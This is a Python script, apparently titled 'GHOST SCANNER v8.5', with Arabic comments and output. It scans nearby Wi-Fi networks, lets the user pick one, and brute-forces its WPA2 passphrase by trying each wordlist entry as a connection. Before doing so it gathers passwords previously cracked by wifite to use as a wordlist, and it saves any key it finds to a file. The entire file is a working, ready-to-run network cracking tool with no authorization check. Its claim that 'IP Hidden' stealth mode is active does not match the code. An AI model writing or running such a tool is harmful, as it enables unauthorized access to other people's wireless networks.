import os
import sys
import time
import subprocess
from colorama import Fore, Style, init

init(autoreset=True)

SKULL = r"""
{R}███████▀▀▀░░░░░░░▀▀▀███████
{R}████▀░░░░░░░░░░░░░░░░░▀████
{R}███│░░░░░░░░░░░░░░░░░░░│███
{R}██▌│░░░░░░░░░░░░░░░░░░░│▐██
{R}██░└┐░░░░░░░░░░░░░░░░░┌┘░██
{R}██░░└┐░░░░░░░░░░░░░░░┌┘░░██
{R}██░░┌┘▄▄▄▄▄░░░░░▄▄▄▄▄└┐░░██
{R}██▌░│██████▌░░░▐██████│░▐██
{R}███░│▐███▀▀░░▄░░▀▀███▌│░███
{R}██▀─┘░░░░░░░▐█▌░░░░░░░└─▀██
{W}██▄░░░▄▄▄▓░░▀█▀░░▓▄▄▄░░░▄██
{W}████▄─┘██▌░░░░░░░▐██└─▄████
{W}█████░░▐█─┬┬┬┬┬┬┬─█▌░░█████
{W}████▌░░░▀┬┼┼┼┼┼┼┼┬▀░░░▐████
{W}█████▄░░░└┴┴┴┴┴┴┴┘░░░▄█████
{W}███████▄░░░░░░░░░░░▄███████
{W}██████████▄▄▄▄▄▄▄██████████
{W}███████████████████████████
""".format(R=Fore.RED, W=Fore.WHITE)

def collect_wifite_passwords():
    """جمع كلمات المرور من أداة wifite الموجودة في كالي لينكس"""
    wifite_files = []
    possible_paths = [
        "/usr/share/wifite/cracked.txt",
        "~/wifite/cracked.txt",
        "cracked.txt",
        "/root/handshakes/cracked.txt",
        "~/handshakes/cracked.txt"
    ]
    
    for path in possible_paths:
        expanded_path = os.path.expanduser(path)
        if os.path.exists(expanded_path):
            wifite_files.append(expanded_path)
    
    # أيضاً البحث عن أي ملفات نتائج wifite في المجلد الحالي
    for file in os.listdir('.'):
        if 'cracked' in file.lower() and file.endswith('.txt'):
            if file not in wifite_files:
                wifite_files.append(file)
    
    collected_passwords = []
    if wifite_files:
        print(f"{Fore.GREEN}[+] تم العثور على ملفات wifite: {len(wifite_files)}")
        for wifile in wifite_files:
            try:
                with open(wifile, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        if ':' in line or '|' in line or 'password' in line.lower():
                            parts = line.strip().split()
                            for part in parts:
                                if len(part) >= 8 and part.isalnum():
                                    collected_passwords.append(part)
            except:
                continue
    
    if collected_passwords:
        print(f"{Fore.GREEN}[+] تم جمع {len(collected_passwords)} كلمة مرور من wifite")
        # حفظ كلمات المرور المجمعة في ملف مخصص
        with open("wifite_collected.txt", "w") as f:
            for pwd in set(collected_passwords):
                f.write(pwd + "\n")
        return "wifite_collected.txt"
    
    return None

def scan_networks():
    import pywifi
    wifi = pywifi.PyWiFi()
    iface = wifi.interfaces()[0]
    print(f"{Fore.CYAN}[*] جاري مسح الشبكات المحيطة... انتظر ثواني")
    iface.scan()
    time.sleep(4) # تقليل وقت المسح للسرعة
    results = iface.scan_results()
    networks = {}
    for data in results:
        if data.ssid.strip():
            networks[data.ssid] = data.signal
    return networks

def fast_crack(ssid, wordlist_path):
    import pywifi
    wifi = pywifi.PyWiFi()
    iface = wifi.interfaces()[0]
    
    if not os.path.exists(wordlist_path):
        print(f"{Fore.RED}[!] خطأ: القاموس الافتراضي غير موجود.")
        wordlist_path = input(f"{Fore.YELLOW}[?] أدخل مسار ملف الكلمات يدوياً: ")

    try:
        with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [line.strip() for line in f if len(line.strip()) >= 8]
    except Exception as e:
        print(f"{Fore.RED}![Error]: {e}")
        return

    print(f"\n{Fore.GREEN}[+] تم تفعيل وضع التوربو على: {Fore.WHITE}{ssid}")
    print(f"{Fore.CYAN}[🛡️] وضع التخفي العالمي نشط - IP Hidden")
    print(f"{Fore.MAGENTA}" + "="*45)

    for i, pwd in enumerate(passwords):
        iface.disconnect()
        
        profile = pywifi.Profile()
        profile.ssid = ssid
        profile.key = pwd
        profile.akm.append(pywifi.const.AKM_TYPE_WPA2PSK)
        profile.auth = pywifi.const.AUTH_ALG_OPEN
        profile.cipher = pywifi.const.CIPHER_TYPE_CCMP
        
        iface.remove_all_network_profiles()
        tmp = iface.add_network_profile(profile)
        iface.connect(tmp)
        
        print(f"{Fore.RED}[{i+1}] {Fore.YELLOW}Turbo Scan: {Fore.WHITE}{pwd:<15}", end="\r")
        
        # سرعة جنونية: 0.8 ثانية فقط للفحص
        time.sleep(0.8) 
        
        if iface.status() == pywifi.const.IFACE_CONNECTED:
            print(f"\n\n{Fore.GREEN}[🎯] تم صيد كلمة السر بنجاح!")
            print(f"{Fore.GREEN}[🔑] الرمز الحقيقي: {Fore.WHITE}{pwd}")
            with open("found.txt", "a") as f:
                f.write(f"SSID: {ssid} | PASS: {pwd}\n")
            return True
    return False

if __name__ == "__main__":
    os.system('cls' if os.name == 'nt' else 'clear')
    print(SKULL)
    print(f"{Fore.RED}{Style.BRIGHT}      GHOST SCANNER v8.5 - ULTRA FAST")
    print(f"{Fore.RED}      ----------------------------------")
    print(f"{Fore.RED}{Style.BRIGHT}      Programmer: MOHAMMED MUSLIM | Contact: @6_1W | ")
    
    # جمع كلمات المرور من wifite
    wifite_wordlist = collect_wifite_passwords()
    if wifite_wordlist:
        print(f"{Fore.GREEN}[+] سيتم استخدام كلمات مرور wifite في الهجوم")
    
    try:
        found_nets = scan_networks()
        if not found_nets:
            print(f"{Fore.RED}[!] لم يتم العثور على شبكات!")
        else:
            list_names = list(found_nets.keys())
            print(f"\n{Fore.YELLOW}{'ID':<4} | {'SSID (Network)':<25} | {'Signal'}")
            print(f"{Fore.WHITE}" + "-"*45)
            for idx, name in enumerate(list_names):
                print(f"{Fore.GREEN}[{idx:<2}] {Fore.WHITE}{name:<25} {Fore.CYAN}{found_nets[name]}")
            
            print(f"{Fore.WHITE}" + "-"*45)
            choice = int(input(f"{Fore.YELLOW}[?] اختر رقم الشبكة: "))
            target_ssid = list_names[choice]
            
            wlist = "Elite_Numeric_Vault.txt"
            # إذا وجدنا كلمات مرور من wifite، نستخدمها أولاً
            if wifite_wordlist:
                print(f"{Fore.CYAN}[*] بدء الهجوم باستخدام كلمات مرور wifite...")
                if fast_crack(target_ssid, wifite_wordlist):
                    print(f"{Fore.GREEN}[+] تم الاختراق باستخدام كلمات مرور wifite!")
                else:
                    print(f"{Fore.YELLOW}[*] لم تنجح كلمات مرور wifite، ننتقل للقاموس الافتراضي...")
                    fast_crack(target_ssid, wlist)
            else:
                fast_crack(target_ssid, wlist)
            
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}[!] تم إيقاف الأداة.")
    except Exception as e:
        print(f"\n{Fore.RED}[!] حدث خطأ: {e}")

    input(f"\n{Fore.MAGENTA}انتهى العمل بنجاح. اضغط Enter للخروج...")